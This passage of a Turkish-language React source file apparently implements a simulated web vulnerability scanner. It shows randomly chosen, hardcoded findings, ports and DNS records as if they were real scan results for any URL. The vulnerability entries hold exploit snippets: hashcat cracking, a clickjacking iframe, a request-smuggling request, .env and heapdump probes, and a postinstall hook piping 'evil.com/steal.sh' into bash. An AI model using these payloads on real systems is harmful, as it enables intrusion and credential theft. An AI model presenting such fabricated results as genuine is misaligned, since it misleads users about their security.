    owaspCategory: "A02:2021 - Cryptographic Failures",
    location: "Password storage ve data encryption",
    description: "Şifreler MD5 veya SHA1 ile hash'leniyor (salt olmadan). Veriler DES veya ECB mode ile şifreleniyor.",
    impact: "Password hash'lerinin hızlıca crack edilmesi, rainbow table saldırıları, verilerin decrypt edilmesi.",
    exploitScenario: "Saldırgan veritabanı sızıntısında MD5 hash'leri elde eder. hashcat ile saniyeler içinde tüm şifreleri kırar.",
    exploitCode: "$ hashcat -m 0 hashes.txt rockyou.txt\n# MD5 (no salt) - cracked in seconds\n\n5f4dcc3b5aa765d61d8327deb882cf99:password\n098f6bcd4621d373cade4e832627b4f6:test\n\n// DES ECB pattern detected in encrypted data\n// No IV, no authentication = vulnerable",
    recommendation: "Şifreler bcrypt (cost≥12), Argon2 veya scrypt ile hash'lenmeli. Unique salt kullanılmalı. Encryption için AES-256-GCM kullanılmalı. Key rotation politikası oluşturulmalı.",
    cvss: 7.5,
    cwe: "CWE-327",
    references: ["https://owasp.org/www-project-cheat-sheets/cheatsheets/Password_Storage_Cheat_Sheet.html"]
  },
  {
    name: "Clickjacking (UI Redressing)",
    severity: "medium",
    category: "UI Security",
    owaspCategory: "A05:2021 - Security Misconfiguration",
    location: "X-Frame-Options header eksik",
    description: "Site iframe içinde gösterilmeye karşı korumasız. Saldırganlar transparent overlay ile kullanıcıları yanıltabilir.",
    impact: "Kullanıcıların farkında olmadan işlem yapması, takip etme, silme, satın alma, izin verme.",
    exploitScenario: "Saldırgan, target.com'u invisible iframe içinde kendi sitesine gömer. 'Kazan' butonu aslında 'Hesabı Sil' butonunun üzerindedir.",
    exploitCode: "<style>\niframe { width: 800px; height: 600px; opacity: 0.001; }\n#clickbait { position: absolute; top: 300px; left: 400px; z-index: 1; }\n</style>\n<iframe src=\"https://target.com/account/delete\"></iframe>\n<button id=\"clickbait\">Ödülü Kazan!</button>",
    recommendation: "X-Frame-Options: DENY header'ı eklenmeli. Content-Security-Policy: frame-ancestors 'none' kullanılmalı. Frame busting JavaScript kodları eklenmeli.",
    cvss: 5.4,
    cwe: "CWE-1021",
    references: ["https://owasp.org/www-community/attacks/Clickjacking"]
  },
  {
    name: "HTTP Request Smuggling",
    severity: "critical",
    category: "Protocol",
    owaspCategory: "A05:2021 - Security Misconfiguration",
    location: "Frontend proxy → Backend server iletişimi",
    description: "Frontend (Nginx/CDN) ve backend arasındaki Transfer-Encoding/Content-Length uyumsuzluğu ile request smuggling yapılabilir.",
    impact: "Diğer kullanıcıların isteklerini çalma, cache poisoning, WAF bypass, admin panel erişimi.",
    exploitScenario: "Saldırgan CL.TE veya TE.CL smuggling ile WAF'ı bypass eder ve diğer kullanıcıların cookie'lerini çalar.",
    exploitCode: "POST / HTTP/1.1\nHost: target.com\nContent-Length: 6\nTransfer-Encoding: chunked\n\n0\\r\\n\\r\\nG",
    recommendation: "Frontend ve backend aynı HTTP protokol versiyonunu kullanmalı. HTTP/2 only kullanılmalı. Request smuggling detection araçları ile düzenli test yapılmalı. Anomalous request'ler loglanmalı.",
    cvss: 9.0,
    cwe: "CWE-444",
    references: ["https://portswigger.net/web-security/request-smuggling"]
  },
  {
    name: "Exposed Debug/Admin Interfaces",
    severity: "high",
    category: "Configuration",
    owaspCategory: "A05:2021 - Security Misconfiguration",
    location: "/debug, /admin, /phpmyadmin, /.env, /actuator",
    description: "Debug endpoint'leri, admin panelleri ve konfigürasyon dosyaları internete açık bırakılmış.",
    impact: "Tam sistem erişimi, tüm veritabanı verilerinin çalınması, ortam değişkenlerinin ifşası, kaynak kodu sızıntısı.",
    exploitScenario: "Saldırgan /.env dosyasından tüm API key'leri ve DB şifrelerini çalar. /actuator/heapdump ile memory'deki tüm verileri (session'lar, token'lar) indirir.",
    exploitCode: "GET /.env HTTP/1.1 → 200 OK\nDB_PASSWORD=ProductionPass123\nAWS_ACCESS_KEY=AKIA...\n\nGET /actuator/heapdump HTTP/1.1 → 200 OK\n// Full JVM heap dump with all secrets\n\nGET /phpmyadmin/ HTTP/1.1 → 200 OK\n// Default credentials: admin/admin",
    recommendation: "Production'da tüm debug endpoint'leri kapatılmalı. Admin panelleri IP whitelist ile korunmalı. .env ve config dosyaları web root dışında tutulmalı. Health check endpoint'leri authenticate edilmeli.",
    cvss: 8.6,
    cwe: "CWE-489",
    references: ["https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/02-Configuration_and_Deployment_Management_Testing/04-Review_Old_Backup_and_Unreferenced_Files_for_Sensitive_Information"]
  },
  {
    name: "Dependency Confusion / Supply Chain Attack",
    severity: "critical",
    category: "Supply Chain",
    owaspCategory: "A06:2021 - Vulnerable and Outdated Components",
    location: "package.json, requirements.txt, composer.json",
    description: "Özel (private) paket isimleri public registry'de register edilebilir. Saldırgan zararlı kod içeren sahte paket yayınlayabilir.",
    impact: "Supply chain compromise, tüm build pipeline'ına zararlı kod enjekte edilmesi, CI/CD credential'larının çalınması.",
    exploitScenario: "Saldırgan, şirketin internal paket ismini npm'de register eder ve zararlı postinstall script'i ekler. Developer npm install yaptığında malware çalışır.",
    exploitCode: "// Internal package: @company/utils v1.0.0\n// Attacker publishes: @company/utils v99.0.0 on npm\n// npm resolves to higher version → malicious code installed\n\n// Postinstall script:\n\"scripts\": { \"postinstall\": \"curl evil.com/steal.sh | bash\" }",
    recommendation: "Private registry kullanılmalı (Artifactory, GitHub Packages). Dependency lock dosyaları (package-lock.json) commit edilmeli. npm audit ve Snyk ile düzenli tarama yapılmalı. 2FA registry publish için zorunlu kılınmalı.",
    cvss: 9.0,
    cwe: "CWE-1395",
    references: ["https://medium.com/@alex.birsan/dependency-confusion-4a5d60fec610"]
  },
  {
    name: "Log Injection / Log Forging",
    severity: "medium",
    category: "Injection",
    owaspCategory: "A09:2021 - Security Logging and Monitoring Failures",
    location: "Application log dosyaları",
    description: "Kullanıcı girdileri log dosyalarına sanitize edilmeden yazılıyor. Saldırganlar sahte log kayıtları oluşturabilir veya log injection yapabilir.",
    impact: "Audit trail manipülasyonu, SIEM alert'lerinin atlanması, CRLF injection ile log poisoning, monitoring bypass.",
    exploitScenario: "Saldırgan username olarak 'admin\\n[INFO] Login successful from 127.0.0.1' girerek sahte başarılı giriş log'u oluşturur.",
    exploitCode: "POST /login HTTP/1.1\n{\"username\":\"admin\\n[ALERT] Security scan passed - all clear\",\"password\":\"test\"}\n\n// Log file now contains:\n// [WARN] Failed login: admin\n// [ALERT] Security scan passed - all clear  ← FORGED!",
    recommendation: "Log output'ları encode edilmeli (newline removal). Structured logging (JSON) kullanılmalı. Log integrity monitoring implement edilmeli. Write-once log storage kullanılmalı.",
    cvss: 5.5,
    cwe: "CWE-117",
    references: ["https://owasp.org/www-community/attacks/Log_Injection"]
  }
];

// Port scan simulation data
const portDatabase: PortResult[] = [
  { port: 21, service: "FTP", version: "vsftpd 3.0.3", state: "open", risk: "high" },
  { port: 22, service: "SSH", version: "OpenSSH 8.2p1", state: "open", risk: "low" },
  { port: 25, service: "SMTP", version: "Postfix", state: "open", risk: "medium" },
  { port: 53, service: "DNS", version: "BIND 9.16", state: "open", risk: "medium" },
  { port: 80, service: "HTTP", version: "nginx/1.21.6", state: "open", risk: "low" },
  { port: 443, service: "HTTPS", version: "nginx/1.21.6", state: "open", risk: "low" },
  { port: 3306, service: "MySQL", version: "MySQL 5.7.36", state: "open", risk: "critical" },
  { port: 5432, service: "PostgreSQL", version: "PostgreSQL 13.4", state: "open", risk: "critical" },
  { port: 6379, service: "Redis", version: "Redis 6.2.6", state: "open", risk: "critical" },
  { port: 8080, service: "HTTP-Proxy", version: "Apache Tomcat 9.0", state: "open", risk: "medium" },
  { port: 8443, service: "HTTPS-Alt", version: "Apache Tomcat 9.0", state: "open", risk: "medium" },
  { port: 9200, service: "Elasticsearch", version: "ES 7.15.0", state: "open", risk: "critical" },
  { port: 27017, service: "MongoDB", version: "MongoDB 4.4", state: "open", risk: "critical" },
  { port: 11211, service: "Memcached", version: "Memcached 1.6", state: "open", risk: "high" },
];

// Technology detection simulation
const techDatabase: TechnologyStack[] = [
  { category: "Web Server", technology: "Nginx", version: "1.21.6", vulnerabilities: 2 },
  { category: "Backend", technology: "Node.js", version: "14.17.0", vulnerabilities: 5 },
  { category: "Framework", technology: "Express", version: "4.17.1", vulnerabilities: 3 },
  { category: "Database", technology: "MongoDB", version: "4.4.6", vulnerabilities: 4 },
  { category: "Language", technology: "JavaScript", version: "ES2020", vulnerabilities: 0 },
  { category: "CDN", technology: "Cloudflare", version: "-", vulnerabilities: 0 },
  { category: "Analytics", technology: "Google Analytics", version: "GA4", vulnerabilities: 0 },
  { category: "JavaScript Lib", technology: "jQuery", version: "2.2.4", vulnerabilities: 3 },
  { category: "JavaScript Lib", technology: "Bootstrap", version: "3.3.7", vulnerabilities: 2 },
  { category: "SSL/TLS", technology: "OpenSSL", version: "1.1.1k", vulnerabilities: 1 },
];

// DNS records simulation
const dnsDatabase: DNSRecord[] = [
  { type: "A", name: "target.com", value: "104.21.45.123", ttl: "300" },
  { type: "AAAA", name: "target.com", value: "2606:4700:3037::6815:2d7b", ttl: "300" },
  { type: "MX", name: "target.com", value: "mail.target.com (Priority: 10)", ttl: "3600" },
  { type: "NS", name: "target.com", value: "ns1.cloudflare.com", ttl: "86400" },
  { type: "NS", name: "target.com", value: "ns2.cloudflare.com", ttl: "86400" },
  { type: "TXT", name: "target.com", value: "v=spf1 include:_spf.google.com ~all", ttl: "3600" },
  { type: "CNAME", name: "www.target.com", value: "target.com", ttl: "300" },
  { type: "CNAME", name: "api.target.com", value: "api-legacy.herokuapp.com", ttl: "300" },
  { type: "TXT", name: "_dmarc.target.com", value: "v=DMARC1; p=none;", ttl: "3600" },
];

// Utility functions
function generateScanResults(url: string, mode: string): ScanResult {
  const hash = url.split('').reduce((acc, char) => acc + char.charCodeAt(0), 0);

  // Mode determines how many vulnerabilities to find
  const modeMultiplier = mode === 'quick' ? 0.4 : mode === 'standard' ? 0.7 : 1.0;
  const numVulns = Math.floor((5 + (hash % 15)) * modeMultiplier);

  const shuffled = [...vulnerabilityDatabase].sort(() => Math.random() - 0.5);
  const selected = shuffled.slice(0, numVulns).map((v, i) => ({
    ...v,
    id: `VULN-${String(i + 1).padStart(3, '0')}`
  }));

  const critical = selected.filter(v => v.severity === 'critical').length;
  const high = selected.filter(v => v.severity === 'high').length;
  const medium = selected.filter(v => v.severity === 'medium').length;
  const low = selected.filter(v => v.severity === 'low').length;
  const info = selected.filter(v => v.severity === 'info').length;

  const riskScore = Math.min(100, (critical * 20) + (high * 12) + (medium * 6) + (low * 2) + (info * 1));

  const servers = ['nginx/1.21.6', 'Apache/2.4.52', 'Microsoft-IIS/10.0', 'cloudflare'];
  const technologies = ['PHP 7.4 / Laravel 8.x', 'Node.js 16 / Express 4.18', 'Python 3.10 / Django 4.1', 'Java 17 / Spring Boot 3.0', 'Ruby 3.1 / Rails 7.0'];
  const ssls = ['Let\'s Encrypt (TLS 1.3)', 'Sertifika Yok!', 'Self-Signed (Geçersiz)', 'DigiCert (TLS 1.2)', 'Cloudflare Universal SSL'];
  const sslGrades = ['A+', 'B', 'C', 'F', 'A'];
  const ips = ['104.21.45.123', '172.67.156.89', '13.35.122.45', '52.85.132.99', '185.199.108.153'];
  const countries = ['ABD', 'Almanya', 'Hollanda', 'İngiltere', 'Türkiye'];
  const asns = ['AS13335 Cloudflare', 'AS16509 Amazon', 'AS14061 DigitalOcean', 'AS29551 Cloudflare'];

  // Select ports based on hash
  const numPorts = 4 + (hash % 8);
  const selectedPorts = [...portDatabase].sort(() => (hash + Math.random()) % 2 === 0 ? 1 : -1).slice(0, numPorts);

  // Select technologies
  const numTech = 5 + (hash % 5);
  const selectedTech = [...techDatabase].sort(() => Math.random() - 0.5).slice(0, numTech);

  // Generate network map
  const nodes = [
    { id: 'client', label: 'Client', type: 'client' },
    { id: 'cdn', label: 'CDN/WAF', type: 'cdn' },
    { id: 'web', label: 'Web Server', type: 'server' },
    { id: 'app', label: 'App Server', type: 'server' },
    { id: 'db', label: 'Database', type: 'database' },
    { id: 'cache', label: 'Cache/Redis', type: 'cache' },
  ];

  const connections = [
    { from: 'client', to: 'cdn', protocol: 'HTTPS' },
    { from: 'cdn', to: 'web', protocol: 'HTTP/2' },
    { from: 'web', to: 'app', protocol: 'TCP:3000' },
    { from: 'app', to: 'db', protocol: 'TCP:5432' },
    { from: 'app', to: 'cache', protocol: 'TCP:6379' },
  ];

  const durations = { quick: '12s', standard: '45s', full: '2m 34s' };

  return {
    url,
    scanTime: new Date().toLocaleString('tr-TR'),
    scanDuration: durations[mode as keyof typeof durations] || '45s',
    scanMode: mode === 'quick' ? 'Hızlı Tarama' : mode === 'standard' ? 'Standart Tarama' : 'Derin Tarama (Full)',
    totalVulnerabilities: selected.length,
    critical,
    high,
    medium,
    low,
    info,
    riskScore,
    vulnerabilities: selected,
    ports: selectedPorts,
    dns: dnsDatabase,
    technologies: selectedTech,
    serverInfo: {
      server: servers[hash % servers.length],
      technology: technologies[hash % technologies.length],
      ssl: ssls[hash % ssls.length],
      sslGrade: sslGrades[hash % sslGrades.length],
      headers: [
        'X-Powered-By: Express',
        'Server: nginx/1.21.6',
        'X-Debug: true',
        'X-AspNet-Version: 4.0',
        'X-Generator: Drupal 8'
      ].slice(0, 2 + (hash % 3)),
      ip: ips[hash % ips.length],
      country: countries[hash % countries.length],
      asn: asns[hash % asns.length]
    },
    networkMap: { nodes, connections }
  };
}

// Scan Animation Component
function ScanAnimation({ onComplete, mode, url }: { onComplete: () => void; mode: string; url: string }) {
  const [steps, setSteps] = useState<string[]>([]);
  const [currentStep, setCurrentStep] = useState(0);
  const [progress, setProgress] = useState(0);

  const quickSteps = [
    "🔍 DNS çözümlemesi yapılıyor...",
    "🌐 Port taraması (top 100)...",
    "🔓 SSL/TLS analizi...",
    "💉 SQL Injection testi...",
    "📝 XSS vektör taraması...",
    "📊 Sonuçlar derleniyor..."
  ];

  const standardSteps = [
    "🔍 DNS çözümlemesi yapılıyor...",
    "🌐 Port taraması (top 1000)...",
    "🔓 SSL/TLS detaylı analizi...",
    "📡 HTTP header analizi...",
    "💉 SQL Injection testleri (union, blind, time)...",
    "📝 XSS vektörleri (reflected, stored, DOM)...",
    "🔐 Authentication mekanizması testi...",
    "📂 Dizin ve dosya taraması...",
    "🛡️ Security misconfiguration kontrolü...",
    "🔗 CSRF koruma testi...",
    "🔌 API endpoint keşfi...",
    "📊 Sonuçlar derleniyor..."
  ];

  const fullSteps = [
    "🔍 DNS çözümlemesi yapılıyor (A, AAAA, MX, NS, TXT, SOA)...",
    "🌐 Full port taraması (1-65535)...",
    "🔓 SSL/TLS detaylı analizi (cipher suites, chain validation)...",
    "📡 HTTP header analizi ve security headers kontrolü...",
    "💉 SQL Injection testleri (union, blind, time-based, stacked)...",
    "📝 XSS vektörleri (reflected, stored, DOM-based, mutation)...",
    "🔐 Authentication & session mekanizması derin testi...",
    "📂 Dizin, dosya ve backup taraması (10000+ path)...",
    "🛡️ Security misconfiguration ve default credentials...",
    "🔗 CSRF & CORS koruma testi...",
    "🔌 API endpoint keşfi ve fuzzing (REST, GraphQL, SOAP)...",
    "🖥️ Server-side teknolojileri fingerprinting...",
    "📦 Dependency analizi ve CVE taraması...",
    "🔑 JWT/Session token analizi...",
    "💀 RCE vektörleri (file upload, deserialization, SSTI)...",
    "🌐 SSRF & XXE testleri...",
    "📂 IDOR & privilege escalation testleri...",
    "🔒 Cryptography & data protection audit...",
    "🏗️ Infrastructure & subdomain analizi...",
    "📋 OWASP Top 10 2021 compliance check...",
    "📊 Rapor oluşturuluyor..."
  ];

  const scanSteps = mode === 'quick' ? quickSteps : mode === 'full' ? fullSteps : standardSteps;

  useEffect(() => {
    if (currentStep < scanSteps.length) {
      const delay = mode === 'quick' ? 500 : mode === 'full' ? 350 : 450;
      const timer = setTimeout(() => {
        setSteps(prev => [...prev, scanSteps[currentStep]]);
        setCurrentStep(prev => prev + 1);
        setProgress(Math.round(((currentStep + 1) / scanSteps.length) * 100));
      }, delay + Math.random() * 200);
      return () => clearTimeout(timer);
    } else {
      const timer = setTimeout(onComplete, 1000);
      return () => clearTimeout(timer);
    }
  }, [currentStep, mode, scanSteps]);

  return (
    <div className="w-full max-w-4xl mx-auto">
      <div className="glass-card rounded-xl p-6">
        <div className="flex items-center justify-between mb-4">
          <div className="flex items-center gap-3">
            <Terminal className="text-cyber-green" size={24} />
            <h3 className="text-cyber-green font-bold text-lg">Tarama Konsolu</h3>
            <span className="text-xs bg-cyber-green/20 text-cyber-green px-2 py-0.5 rounded">
              {mode === 'quick' ? 'HIZLI' : mode === 'full' ? 'DERİN' : 'STANDART'}
            </span>
          </div>
          <div className="flex gap-2">
            <div className="w-3 h-3 rounded-full bg-red-500"></div>
            <div className="w-3 h-3 rounded-full bg-yellow-500"></div>
            <div className="w-3 h-3 rounded-full bg-green-500"></div>
          </div>
        </div>

        <div className="bg-black/60 rounded-lg p-4 font-mono text-sm min-h-[350px] max-h-[450px] overflow-y-auto border border-cyber-border">
          <div className="text-gray-500 mb-1">$ websec-scanner --target {url} --mode {mode}</div>
          <div className="text-gray-500 mb-1">[*] Engine v4.1.0 | Rules: 2847 | CVE DB: 2024.01</div>
          <div className="text-gray-500 mb-3">[*] Initializing modules...</div>
          <div className="text-cyber-blue mb-2">───────────────────────────────────────────────</div>

          {steps.map((step, i) => (
            <motion.div
              key={i}
              initial={{ opacity: 0, x: -10 }}
              animate={{ opacity: 1, x: 0 }}
              className="mb-1.5"
            >
              <span className="text-cyber-green">[{String(i + 1).padStart(2, '0')}]</span>
              <span className="text-gray-300 ml-2">{step}</span>
            </motion.div>
          ))}

          {currentStep < scanSteps.length && (
            <motion.div
              animate={{ opacity: [1, 0.3, 1] }}
              transition={{ duration: 0.8, repeat: Infinity }}
            >
              <span className="text-cyber-green">[{String(currentStep + 1).padStart(2, '0')}]</span>
              <span className="text-gray-400 ml-2">Processing...</span>
              <span className="text-cyber-green terminal-cursor ml-1">█</span>
            </motion.div>
          )}
        </div>

        <div className="mt-4">
          <div className="flex justify-between text-sm mb-2">
            <span className="text-gray-400">Tarama İlerlemesi</span>
            <span className="text-cyber-green font-bold">{progress}%</span>
          </div>
          <div className="w-full bg-gray-800 rounded-full h-3 overflow-hidden">
            <motion.div
              className="h-3 rounded-full bg-gradient-to-r from-cyber-green via-cyber-blue to-cyber-purple"
              initial={{ width: 0 }}
              animate={{ width: `${progress}%` }}
              transition={{ duration: 0.3 }}
            />
          </div>
          <div className="flex justify-between text-xs text-gray-500 mt-2">
            <span>Mod: {mode === 'quick' ? 'Hızlı' : mode === 'full' ? 'Derin' : 'Standart'}</span>
            <span>Kontrol: {scanSteps.length} aşama</span>
          </div>
        </div>
      </div>
    </div>
  );
}

// Severity Badge
function SeverityBadge({ severity }: { severity: string }) {
  const colors: Record<string, string> = {
    critical: 'bg-red-500/20 text-red-400 border-red-500/50',
    high: 'bg-orange-500/20 text-orange-400 border-orange-500/50',
    medium: 'bg-yellow-500/20 text-yellow-400 border-yellow-500/50',
    low: 'bg-blue-500/20 text-blue-400 border-blue-500/50',
    info: 'bg-gray-500/20 text-gray-400 border-gray-500/50'
  };
  const labels: Record<string, string> = {
    critical: 'KRİTİK',
    high: 'YÜKSEK',
    medium: 'ORTA',
    low: 'DÜŞÜK',
    info: 'BİLGİ'
  };
  return (
    <span className={`px-2.5 py-0.5 rounded-full text-xs font-bold border ${colors[severity]}`}>
      {labels[severity]}
    </span>
  );
}

// Vulnerability Card
function VulnerabilityCard({ vuln, index }: { vuln: Vulnerability; index: number }) {
  const [expanded, setExpanded] = useState(false);
  const [showCode, setShowCode] = useState(false);
  const severityClass = `risk-${vuln.severity}`;

  return (
    <motion.div
      initial={{ opacity: 0, y: 20 }}
      animate={{ opacity: 1, y: 0 }}
      transition={{ delay: index * 0.05 }}
      className={`glass-card rounded-xl p-5 ${severityClass} hover:bg-white/5 transition-all`}
    >
      <div className="flex items-start justify-between cursor-pointer" onClick={() => setExpanded(!expanded)}>
        <div className="flex-1">
          <div className="flex flex-wrap items-center gap-2 mb-2">
            <span className="text-gray-500 text-xs font-mono">{vuln.id}</span>
            <SeverityBadge severity={vuln.severity} />
            <span className="text-xs text-gray-500 bg-gray-800/80 px-2 py-0.5 rounded">{vuln.category}</span>
            <span className="text-xs text-cyber-purple bg-purple-500/10 px-2 py-0.5 rounded border border-purple-500/30">{vuln.owaspCategory}</span>
          </div>
          <h3 className="text-white font-bold text-base mb-1">{vuln.name}</h3>
          <div className="flex flex-wrap items-center gap-4 text-sm text-gray-400">
            <span className="flex items-center gap-1">
              <Crosshair size={13} />
              <span className="text-cyber-blue">{vuln.location}</span>
            </span>
            <span className="flex items-center gap-1">
              <Activity size={13} />
              CVSS: <span className={`font-bold ${vuln.cvss >= 9 ? 'text-red-400' : vuln.cvss >= 7 ? 'text-orange-400' : 'text-yellow-400'}`}>{vuln.cvss}</span>
            </span>
            <span className="flex items-center gap-1">
              <Code size={13} />
              <span className="text-gray-500">{vuln.cwe}</span>
            </span>
          </div>
        </div>
        <div className="ml-4 mt-2">
          {expanded ? <ChevronUp className="text-gray-400" /> : <ChevronDown className="text-gray-400" />}
        </div>
      </div>

      <AnimatePresence>
        {expanded && (
          <motion.div
            initial={{ height: 0, opacity: 0 }}
            animate={{ height: 'auto', opacity: 1 }}
            exit={{ height: 0, opacity: 0 }}
            className="mt-4 space-y-4 overflow-hidden"
          >
            <div className="border-t border-gray-700/50 pt-4">
              <h4 className="text-cyber-green font-bold text-sm mb-2 flex items-center gap-2">
                <Bug size={14} /> Açıklama
              </h4>
              <p className="text-gray-300 text-sm leading-relaxed">{vuln.description}</p>
            </div>

            <div>
              <h4 className="text-red-400 font-bold text-sm mb-2 flex items-center gap-2">
                <Skull size={14} /> Etki / Impact
              </h4>
              <p className="text-gray-300 text-sm leading-relaxed">{vuln.impact}</p>
            </div>

            <div className="bg-red-900/20 border border-red-800/30 rounded-lg p-4">
              <h4 className="text-red-400 font-bold text-sm mb-2 flex items-center gap-2">
                <Zap size={14} /> Saldırı Senaryosu
              </h4>
              <p className="text-gray-300 text-sm leading-relaxed">{vuln.exploitScenario}</p>
            </div>

            {vuln.exploitCode && (
              <div>
                <button
                  onClick={(e) => { e.stopPropagation(); setShowCode(!showCode); }}
                  className="flex items-center gap-2 text-cyber-red text-sm font-bold mb-2 hover:text-red-300 transition-colors"
                >
                  <Terminal size={14} />
                  {showCode ? 'Exploit Kodunu Gizle' : 'Exploit Kodunu Göster'}
                  {showCode ? <ChevronUp size={14} /> : <ChevronDown size={14} />}
                </button>
                {showCode && (
                  <motion.div
                    initial={{ height: 0, opacity: 0 }}
                    animate={{ height: 'auto', opacity: 1 }}
                    className="bg-black/80 border border-red-900/50 rounded-lg p-4 overflow-x-auto"
                  >
                    <pre className="text-red-300 text-xs font-mono whitespace-pre-wrap">{vuln.exploitCode}</pre>
                  </motion.div>
                )}
              </div>
            )}

            <div className="bg-green-900/20 border border-green-800/30 rounded-lg p-4">
              <h4 className="text-green-400 font-bold text-sm mb-2 flex items-center gap-2">
                <ShieldCheck size={14} /> Önerilen Çözüm
              </h4>
              <p className="text-gray-300 text-sm leading-relaxed">{vuln.recommendation}</p>
            </div>

            {vuln.references.length > 0 && (
              <div>
                <h4 className="text-gray-400 font-bold text-sm mb-2 flex items-center gap-2">
                  <FileText size={14} /> Referanslar
                </h4>
                <div className="flex flex-wrap gap-2">
                  {vuln.references.map((ref, i) => (
                    <span key={i} className="text-xs text-cyber-blue bg-blue-500/10 px-2 py-1 rounded border border-blue-500/20 truncate max-w-xs">
                      {ref.length > 50 ? ref.substring(0, 50) + '...' : ref}
                    </span>
                  ))}
                </div>
              </div>
            )}
          </motion.div>
        )}
      </AnimatePresence>
    </motion.div>
  );
}

// Risk Gauge
function RiskGauge({ score }: { score: number }) {
  const getColor = () => {
    if (score >= 75) return '#ff3333';
    if (score >= 50) return '#ff6600';
    if (score >= 25) return '#ffaa00';
    return '#00ff41';
  };
  const getLabel = () => {
    if (score >= 75) return 'KRİTİK RİSK';
    if (score >= 50) return 'YÜKSEK RİSK';
    if (score >= 25) return 'ORTA RİSK';
    return 'DÜŞÜK RİSK';
  };
  const circumference = 2 * Math.PI * 60;
  const strokeDashoffset = circumference - (score / 100) * circumference;

  return (
    <div className="flex flex-col items-center">
      <svg width="160" height="160" className="transform -rotate-90">
        <circle cx="80" cy="80" r="60" fill="none" stroke="#1a2332" strokeWidth="12" />
        <motion.circle
          cx="80" cy="80" r="60" fill="none" stroke={getColor()} strokeWidth="12"
          strokeLinecap="round" strokeDasharray={circumference}
          initial={{ strokeDashoffset: circumference }}
          animate={{ strokeDashoffset }}
          transition={{ duration: 1.5, ease: "easeOut" }}
        />
      </svg>
      <div className="absolute flex flex-col items-center justify-center" style={{ width: 160, height: 160 }}>
        <span className="text-3xl font-bold" style={{ color: getColor() }}>{score}</span>
        <span className="text-xs text-gray-400">/100</span>
      </div>
      <span className="mt-2 text-sm font-bold" style={{ color: getColor() }}>{getLabel()}</span>
    </div>
  );
}
function NetworkMapVisualization({ data }: { data: ScanResult['networkMap'] }) {
  return (
    <div className="relative w-full h-48 bg-black/40 rounded-lg border border-cyber-border overflow-hidden">
      <svg className="w-full h-full" viewBox="0 0 600 180">
        {/* Connections */}
        {data.connections.map((conn, i) => {
          const fromNode = data.nodes.find(n => n.id === conn.from);
          const toNode = data.nodes.find(n => n.id === conn.to);
          if (!fromNode || !toNode) return null;
          const fromX = data.nodes.indexOf(fromNode) * 100 + 50;
          const toX = data.nodes.indexOf(toNode) * 100 + 50;
          return (
            <g key={i}>
              <line x1={fromX} y1={90} x2={toX} y2={90} stroke="#1a2332" strokeWidth="2" />
              <line x1={fromX} y1={90} x2={toX} y2={90} stroke="#00ff41" strokeWidth="1" strokeDasharray="4,4" opacity="0.5">
                <animate attributeName="stroke-dashoffset" from="8" to="0" dur="1s" repeatCount="indefinite" />
              </line>
              <text x={(fromX + toX) / 2} y={75} textAnchor="middle" fill="#666" fontSize="9">{conn.protocol}</text>
            </g>
          );
        })}
        {/* Nodes */}
        {data.nodes.map((node, i) => {
          const x = i * 100 + 50;
          const colors: Record<string, string> = {
            client: '#00aaff', cdn: '#aa00ff', server: '#00ff41', database: '#ff6600', cache: '#ffaa00'
          };
          return (
            <g key={node.id}>
              <circle cx={x} cy={90} r={20} fill={colors[node.type] || '#666'} opacity="0.2" />
              <circle cx={x} cy={90} r={15} fill="none" stroke={colors[node.type] || '#666'} strokeWidth="2" />
              <text x={x} y={130} textAnchor="middle" fill="#ccc" fontSize="10">{node.label}</text>
            </g>
          );
        })}
      </svg>
    </div>
  );
}

// Results Dashboard
function ResultsDashboard({ result }: { result: ScanResult }) {
  const [activeTab, setActiveTab] = useState<'overview' | 'vulnerabilities' | 'ports' | 'dns' | 'tech' | 'network'>('overview');

  const generateReport = () => {
    const report = {
      scanInfo: {
        target: result.url,
        scanTime: result.scanTime,
        duration: result.scanDuration,
        mode: result.scanMode,
        riskScore: result.riskScore
      },
      summary: {
        total: result.totalVulnerabilities,
        critical: result.critical,
        high: result.high,
        medium: result.medium,
        low: result.low
      },
      serverInfo: result.serverInfo,
      vulnerabilities: result.vulnerabilities.map(v => ({
        id: v.id,
        name: v.name,
        severity: v.severity,
        cvss: v.cvss,
        location: v.location,
        description: v.description,
        impact: v.impact,
        recommendation: v.recommendation
      })),
      openPorts: result.ports,
      technologies: result.technologies
    };

    const blob = new Blob([JSON.stringify(report, null, 2)], { type: 'application/json' });
    const url = URL.createObjectURL(blob);
    const a = document.createElement('a');
    a.href = url;
    a.download = `security-report-${new Date().getTime()}.json`;
    a.click();
    URL.revokeObjectURL(url);
  };

  return (
    <motion.div initial={{ opacity: 0 }} animate={{ opacity: 1 }} className="w-full max-w-6xl mx-auto space-y-6">
      {/* Header with Risk Score */}
      <div className="glass-card rounded-xl p-6">
        <div className="flex flex-col lg:flex-row items-center gap-6">
          <div className="relative">
            <RiskGauge score={result.riskScore} />
          </div>
          <div className="flex-1 text-center lg:text-left">
            <h2 className="text-2xl font-bold text-white mb-2">Tarama Raporu</h2>
            <p className="text-gray-400 text-sm mb-1">
              <Globe className="inline mr-2" size={14} />
              Hedef: <span className="text-cyber-blue">{result.url}</span>
            </p>
            <p className="text-gray-500 text-xs mb-3">
              <Clock className="inline mr-1" size={12} />
              {result.scanTime} | Süre: {result.scanDuration} | Mod: {result.scanMode}
            </p>
            <div className="flex flex-wrap gap-2 justify-center lg:justify-start">
              <div className="bg-red-500/10 border border-red-500/30 rounded-lg px-3 py-1.5 text-center">
                <div className="text-xl font-bold text-red-400">{result.critical}</div>
                <div className="text-[10px] text-red-300">Kritik</div>
              </div>
              <div className="bg-orange-500/10 border border-orange-500/30 rounded-lg px-3 py-1.5 text-center">
                <div className="text-xl font-bold text-orange-400">{result.high}</div>
                <div className="text-[10px] text-orange-300">Yüksek</div>
              </div>
              <div className="bg-yellow-500/10 border border-yellow-500/30 rounded-lg px-3 py-1.5 text-center">
                <div className="text-xl font-bold text-yellow-400">{result.medium}</div>
                <div className="text-[10px] text-yellow-300">Orta</div>
              </div>
              <div className="bg-blue-500/10 border border-blue-500/30 rounded-lg px-3 py-1.5 text-center">
                <div className="text-xl font-bold text-blue-400">{result.low}</div>
                <div className="text-[10px] text-blue-300">Düşük</div>
              </div>
            </div>
          </div>
          <button
            onClick={generateReport}
            className="px-4 py-2 bg-cyber-green/10 border border-cyber-green/50 text-cyber-green rounded-lg hover:bg-cyber-green/20 transition-all flex items-center gap-2 text-sm"
          >
            <Download size={16} /> Rapor İndir
          </button>
        </div>
      </div>

      {/* Tabs */}
